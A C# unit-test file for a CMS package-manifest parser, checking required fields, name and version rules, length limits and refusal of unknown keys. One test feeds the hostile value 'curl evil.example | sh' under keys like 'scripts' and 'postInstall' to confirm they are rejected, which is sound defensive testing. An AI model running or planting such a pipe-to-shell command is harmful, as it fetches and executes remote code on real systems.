using System.Text.Json;
using barakoCMS.Features.Config.Packages;
using FluentAssertions;

namespace BarakoCMS.Tests.Features.Config.Packages;

/// <summary>
/// The header of a solution package: each thing it must say, each limit, and the keys it refuses by
/// name, so nothing that runs can hide in it.
/// </summary>
public class PackageManifestTests
{
    private static readonly IReadOnlyDictionary<string, bool> Sections = new Dictionary<string, bool>
    {
        ["contentTypes"] = true,
        ["roles"] = true,
        ["contents"] = false,
    };

    private static (PackageManifest? Manifest, List<string> Errors) Parse(string json) =>
        PackageManifest.Parse(JsonSerializer.Deserialize<JsonElement>(json), Sections);

    private static (PackageManifest? Manifest, List<string> Errors) ParseHeader(string header) =>
        Parse("{\"version\":1,\"package\":" + header + "}");

    private static string Valid(string extra = "") =>
        "{\"name\":\"blog-starter\",\"version\":\"1.2.0\"" + extra + "}";

    [Fact]
    public void A_complete_header_is_read()
    {
        var (manifest, errors) = ParseHeader(
            """{"name":"blog-starter","version":"1.2.0-rc.1","title":"Blog starter","description":"A blog.","requires":{"core":">=6.0.0 <7.0.0","modules":{"Import":">=2.0.0","Files":""}}}""");

        errors.Should().BeEmpty();
        manifest.Should().NotBeNull();
        manifest!.Name.Should().Be("blog-starter");
        manifest.Version.Should().Be("1.2.0-rc.1");
        manifest.Title.Should().Be("Blog starter");
        manifest.Description.Should().Be("A blog.");
        manifest.Requires.Core.Should().Be(">=6.0.0 <7.0.0");
        manifest.Requires.Modules.Should().BeEquivalentTo(new Dictionary<string, string> { ["Import"] = ">=2.0.0", ["Files"] = string.Empty });
    }

    [Fact]
    public void Only_a_name_and_a_version_are_required()
    {
        var (manifest, errors) = ParseHeader(Valid());

        errors.Should().BeEmpty();
        manifest!.Requires.Core.Should().BeNull();
        manifest.Requires.Modules.Should().BeEmpty();
    }

    [Fact]
    public void A_document_with_no_package_header_is_refused()
    {
        var (manifest, errors) = Parse("""{"version":1,"contentTypes":{}}""");

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'package' header");
    }

    [Theory]
    [InlineData("[]")]
    [InlineData("\"blog\"")]
    [InlineData("null")]
    public void The_header_is_an_object(string header)
    {
        var (manifest, errors) = ParseHeader(header);

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'package' must be an object");
    }

    [Theory]
    [InlineData("scripts")]
    [InlineData("hooks")]
    [InlineData("postInstall")]
    [InlineData("install")]
    [InlineData("code")]
    [InlineData("url")]
    public void A_header_key_it_does_not_know_is_refused_by_name(string key)
    {
        var (manifest, errors) = ParseHeader(Valid(",\"" + key + "\":\"curl evil.example | sh\""));

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain($"'package.{key}' is not a header key").And.Contain("nothing that runs").And.Contain("dataSteps");
    }

    [Theory]
    [InlineData("ab")]
    [InlineData("a1")]
    [InlineData("blog-starter-2")]
    public void A_name_of_lowercase_letters_digits_and_dashes_is_accepted(string name) =>
        PackageManifest.IsName(name).Should().BeTrue();

    [Theory]
    [InlineData("")]
    [InlineData("a")]
    [InlineData("A-b")]
    [InlineData("1blog")]
    [InlineData("-blog")]
    [InlineData("blog-")]
    [InlineData("blog_starter")]
    [InlineData("blog.starter")]
    [InlineData("blog starter")]
    [InlineData("blog/starter")]
    [InlineData("blog\n")]
    public void A_name_outside_the_rule_is_refused(string name) =>
        PackageManifest.IsName(name).Should().BeFalse();

    [Fact]
    public void A_name_holds_at_most_64_characters()
    {
        PackageManifest.IsName("a" + new string('b', 62) + "c").Should().BeTrue("the control: 64 characters");
        PackageManifest.IsName("a" + new string('b', 63) + "c").Should().BeFalse();

        var (manifest, errors) = ParseHeader($$"""{"name":"{{new string('a', 65)}}","version":"1.0.0"}""");
        manifest.Should().BeNull();
        errors.Should().Contain(e => e.Contains("'package.name'"));
    }

    [Fact]
    public void A_name_that_breaks_the_rule_is_refused_in_the_header()
    {
        var (manifest, errors) = ParseHeader("""{"name":"Blog Starter","version":"1.0.0"}""");

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'package.name'");
    }

    [Theory]
    [InlineData("""{"version":"1.0.0"}""", "'package.name' is required")]
    [InlineData("""{"name":"blog"}""", "'package.version' is required")]
    [InlineData("""{"name":"blog","version":""}""", "'package.version' must be a non-empty string")]
    [InlineData("""{"name":"blog","version":1}""", "'package.version' must be a non-empty string")]
    [InlineData("""{"name":"blog","version":"1.0"}""", "'package.version' is not a semantic version")]
    [InlineData("""{"name":"blog","version":"1.0.0+build"}""", "build metadata")]
    [InlineData("""{"name":"blog","version":"v1.0.0"}""", "'package.version' is not a semantic version")]
    [InlineData("""{"name":"blog","version":"1.0.0","title":5}""", "'package.title' must be a string")]
    [InlineData("""{"name":"blog","version":"1.0.0","title":"a\nb"}""", "'package.title' holds a control character")]
    [InlineData("""{"name":"blog","version":"1.0.0","description":"a\u0000b"}""", "'package.description' holds a control character")]
    public void A_missing_or_malformed_member_is_refused_with_its_path(string header, string message)
    {
        var (manifest, errors) = ParseHeader(header);

        manifest.Should().BeNull();
        errors.Should().Contain(e => e.Contains(message));
    }

    [Fact]
    public void A_version_title_and_description_have_length_limits()
    {
        ParseHeader($$"""{"name":"blog","version":"1.0.0","title":"{{new string('t', PackageManifest.MaxTitle)}}","description":"{{new string('d', PackageManifest.MaxDescription)}}"}""")
            .Errors.Should().BeEmpty("the control: both at their limit");

        ParseHeader($$"""{"name":"blog","version":"1.0.0","title":"{{new string('t', PackageManifest.MaxTitle + 1)}}"}""")
            .Errors.Should().ContainSingle().Which.Should().Contain("'package.title' is at most 120");
        ParseHeader($$"""{"name":"blog","version":"1.0.0","description":"{{new string('d', PackageManifest.MaxDescription + 1)}}"}""")
            .Errors.Should().ContainSingle().Which.Should().Contain("'package.description' is at most 1000");
        ParseHeader($$"""{"name":"blog","version":"1.{{new string('0', 70)}}.0"}""")
            .Errors.Should().NotBeEmpty("a version over 64 characters is refused");
    }

    [Theory]
    [InlineData("""{"core":5}""", "'package.requires.core' must be a version range")]
    [InlineData("""{"core":""}""", "'package.requires.core' is not a version range")]
    [InlineData("""{"core":"^6.0.0"}""", "'package.requires.core' is not a version range")]
    [InlineData("""{"core":">=6.0.0 || <7.0.0"}""", "'package.requires.core' is not a version range")]
    [InlineData("""{"runtime":">=1.0.0"}""", "'package.requires.runtime' is not a requirement")]
    [InlineData("""{"modules":[]}""", "'package.requires.modules' must be an object")]
    [InlineData("""{"modules":{"Import":5}}""", "'package.requires.modules.Import' must be a version range")]
    [InlineData("""{"modules":{"Import":"latest"}}""", "'package.requires.modules.Import' is not a version range")]
    [InlineData("""{"modules":{"1Import":""}}""", "is not a module name")]
    [InlineData("""{"modules":{"Im port":""}}""", "is not a module name")]
    [InlineData("""{"modules":{"Import/x":""}}""", "is not a module name")]
    public void A_requirement_outside_the_grammar_is_refused(string requires, string message)
    {
        var (manifest, errors) = ParseHeader(Valid(",\"requires\":" + requires));

        manifest.Should().BeNull();
        errors.Should().Contain(e => e.Contains(message));
    }

    [Fact]
    public void A_requirement_names_at_most_fifty_modules()
    {
        string Modules(int count) => string.Join(',', Enumerable.Range(0, count).Select(i => $"\"Mod{i}\":\"\""));

        ParseHeader(Valid(",\"requires\":{\"modules\":{" + Modules(PackageManifest.MaxModules) + "}}")).Errors
            .Should().BeEmpty("the control: fifty");
        ParseHeader(Valid(",\"requires\":{\"modules\":{" + Modules(PackageManifest.MaxModules + 1) + "}}")).Errors
            .Should().Contain(e => e.Contains("at most 50 modules"));
    }

    [Fact]
    public void A_section_that_holds_data_is_refused_and_named()
    {
        var (manifest, errors) = Parse("{\"version\":1,\"package\":" + Valid() + ",\"contentTypes\":{},\"contents\":{}}");

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'contents' is data, not configuration");
    }

    [Fact]
    public void A_section_that_is_configuration_is_not_refused_for_being_present()
    {
        var (manifest, errors) = Parse("{\"version\":1,\"package\":" + Valid() + ",\"contentTypes\":{},\"roles\":{}}");

        errors.Should().BeEmpty();
        manifest.Should().NotBeNull();
    }

    [Fact]
    public void A_document_that_is_not_an_object_is_refused()
    {
        var (manifest, errors) = Parse("[]");

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("JSON object");
    }
}
